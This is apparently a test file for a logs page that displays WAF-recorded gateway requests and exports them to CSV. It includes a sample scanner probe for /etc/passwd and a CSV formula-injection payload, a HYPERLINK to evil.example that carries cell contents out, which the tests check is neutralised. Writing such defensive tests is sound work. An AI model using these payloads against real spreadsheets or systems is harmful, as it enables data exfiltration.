import { describe, expect, it, vi } from 'vitest';
import { screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { Logs } from '@/pages/activity/Logs';
import { parseEdgeSearch } from '@/pages/activity/EdgeLog';
import type { EdgeEvent, EdgeResp } from '@/lib/edge';
import { renderWithProviders, q } from '../utils';

const ev = (o: Partial<EdgeEvent>): EdgeEvent => ({
  ts: '2026-10-05T13:14:20.000Z', ip: '203.0.113.224', country: 'US', method: 'GET', path: '/etc/passwd', query: null, host: 'gw', action: 'COUNT', rule: null, counted: ['UnknownPath'],
  ua: 'Mozilla/5.0 (compatible; Nuclei)', tool: { name: 'Nuclei', kind: 'scanner' }, signedIn: false, apiKey: false, ja4: 't13d', requestId: 'r', headers: [{ name: 'authorization', value: 'REDACTED' }], ...o,
});
const resp: EdgeResp = {
  source: 'aws-waf-logs-claude-gateway', total: 2, scanned: 2, truncated: false, bin: '5m',
  facets: { action: [{ v: 'COUNT', n: 1 }, { v: 'ALLOW', n: 1 }], rule: [{ v: 'UnknownPath', n: 1 }], tool: [{ v: 'Nuclei', n: 1 }, { v: 'Claude Desktop', n: 1 }], kind: [{ v: 'scanner', n: 1 }, { v: 'ours', n: 1 }], country: [{ v: 'US', n: 1 }, { v: 'FR', n: 1 }], ip: [{ v: '203.0.113.224', n: 1 }] },
  series: [{ t: '2026-10-05T13:10:00.000Z', allow: 1, count: 1, block: 0 }],
  events: [ev({ ip: '198.51.100.10', path: '/v1/messages', method: 'POST', action: 'ALLOW', counted: [], tool: { name: 'Claude Desktop', kind: 'ours' }, signedIn: true, ts: '2026-10-05T13:15:00.000Z' }), ev({ country: 'FR' })],
};
const edge = vi.fn((_f: Record<string, string>) => q(resp));
vi.mock('@/lib/edge', async (orig) => ({
  ...(await orig<typeof import('@/lib/edge')>()),
  useEdge: (f: Record<string, string>) => edge(f),
  useIpIntel: () => q({ ip: '203.0.113.224', owner: { name: 'EXAMPLE-HOSTING', org: 'Example Hosting, Inc.', network: 'NET-203-0-113-0-1', range: '203.0.113.0/24', country: 'US', registry: 'arin.net', abuse: 'abuse@hosting.example', type: null },
    reverseDns: { name: 'host-203-0-113-224.hosting.example.', confirmed: true }, aws: { service: 'EC2', region: 'us-east-1', prefix: '203.0.113.0/25' },
    traffic: { requests: 164, first: null, last: null, signedIn: false, actions: [{ v: 'COUNT', n: 160 }], tools: [{ v: 'Nuclei', n: 164 }], uas: [{ v: 'Nuclei', n: 164 }], countries: [{ v: 'US', n: 164 }], paths: [{ v: '/etc/passwd', n: 1 }], rules: [] }, gateway: [{ evt: 'auth.denied', n: 164, users: 0, last: '' }] }),
}));
// jsdom has no layout, so the virtual list would render nothing: render every row.
vi.mock('@tanstack/react-virtual', () => ({ useVirtualizer: ({ count }: { count: number }) => ({
  getTotalSize: () => count * 26, scrollToIndex: () => {},
  getVirtualItems: () => Array.from({ length: count }, (_, i) => ({ index: i, key: i, start: i * 26, size: 26 })),
}) }));
vi.mock('@/lib/api', async (orig) => ({ ...(await orig<typeof import('@/lib/api')>()), useApi: () => q(undefined), useLogFacets: () => q(undefined), useLogHistogram: () => q(undefined) }));

describe('Logs → Edge requests', () => {
  it('says the gateway has no WAF when there is no request log', async () => {
    edge.mockImplementation(() => q({ ...resp, total: 0, scanned: 0, series: [], events: [], noWaf: true }));
    try {
      renderWithProviders(<Logs />, { route: '/activity/logs' });
      await userEvent.click(screen.getByRole('radio', { name: 'Edge requests' }));
      expect(await screen.findByText('This gateway has no WAF')).toBeInTheDocument();
      expect(screen.getByText('No WAF request log')).toBeInTheDocument();
    } finally {
      edge.mockImplementation(() => q(resp));
    }
  });
  it('exports CSV in which request values from the internet can\'t run as spreadsheet formulas', async () => {
    const hostile = ev({ path: '=HYPERLINK("https://evil.example/?"&A1,"open")', query: '+cmd', ua: '@SUM(1+1)', tool: { name: '-2+3', kind: 'unknown' } });
    edge.mockImplementation(() => q({ ...resp, total: 1, scanned: 1, events: [hostile] }));
    const blobs: Blob[] = [];
    const created = vi.spyOn(URL, 'createObjectURL').mockImplementation((b) => { blobs.push(b as Blob); return 'blob:x'; });
    const click = vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(() => {});
    try {
      renderWithProviders(<Logs />, { route: '/activity/logs' });
      await userEvent.click(screen.getByRole('radio', { name: 'Edge requests' }));
      await userEvent.click(await screen.findByRole('button', { name: /Export 1/ }));
      const text = await new Promise<string>((r) => { const fr = new FileReader(); fr.onload = () => r(String(fr.result)); fr.readAsText(blobs[0]); });
      const [head, row] = text.split('\n');
      const cells = Object.fromEntries(head.split(',').map((h, i) => [h, row.match(/("([^"]|"")*"|[^,]*)(,|$)/g)![i].replace(/,$/, '')]));
      expect(cells.path).toBe('"\'=HYPERLINK(""https://evil.example/?""&A1,""open"")"');
      expect(cells.query).toBe("'+cmd");
      expect(cells.user_agent).toBe("'@SUM(1+1)");
      expect(cells.tool).toBe("'-2+3");
    } finally { created.mockRestore(); click.mockRestore(); edge.mockImplementation(() => q(resp)); }
  });
  it('parses search tokens', () => {
    expect(parseEdgeSearch('ip:192.0.2.4 country:fr action:block passwd')).toEqual({ ip: '192.0.2.4', country: 'FR', action: 'BLOCK', q: 'passwd' });
  });
  it('switches source and shows who, where and which tool, with the WAF outcome', async () => {
    renderWithProviders(<Logs />, { route: '/activity/logs' });
    await userEvent.click(screen.getByRole('radio', { name: 'Edge requests' }));
    expect(screen.getByRole('radio', { name: 'Edge requests' })).toHaveAttribute('aria-checked', 'true');
    const list = screen.getByRole('region', { name: /Edge requests, oldest first/ });
    const rows = within(list).getAllByRole('button');
    expect(rows[0]).toHaveAccessibleName(/Would block GET \/etc\/passwd from 203\.0\.113\.224 in France, Nuclei/);
    expect(rows[1]).toHaveAccessibleName(/Allowed POST \/v1\/messages from 198\.51\.100\.10 in United States, Claude Desktop/);
    const rail = screen.getByRole('complementary', { name: 'Filters' });
    expect(within(rail).getByText('Scanners')).toBeInTheDocument();
    expect(within(rail).getByText('Would block')).toBeInTheDocument();
    // Quick filter → server filter.
    await userEvent.click(screen.getByRole('button', { name: 'Unknown paths' }));
    expect(edge).toHaveBeenLastCalledWith(expect.objectContaining({ rule: 'UnknownPath' }));
    // Row → detail with the IP owner and redacted headers.
    await userEvent.click(rows[0]);
    expect(await screen.findByText('Example Hosting, Inc.')).toBeInTheDocument();
    expect(screen.getByText('redacted at the WAF')).toBeInTheDocument();
    expect(screen.getByRole('link', { name: /Gateway events from this IP/ })).toHaveAttribute('href', expect.stringContaining('/activity/logs?ip=203.0.113.224'));
  });
});
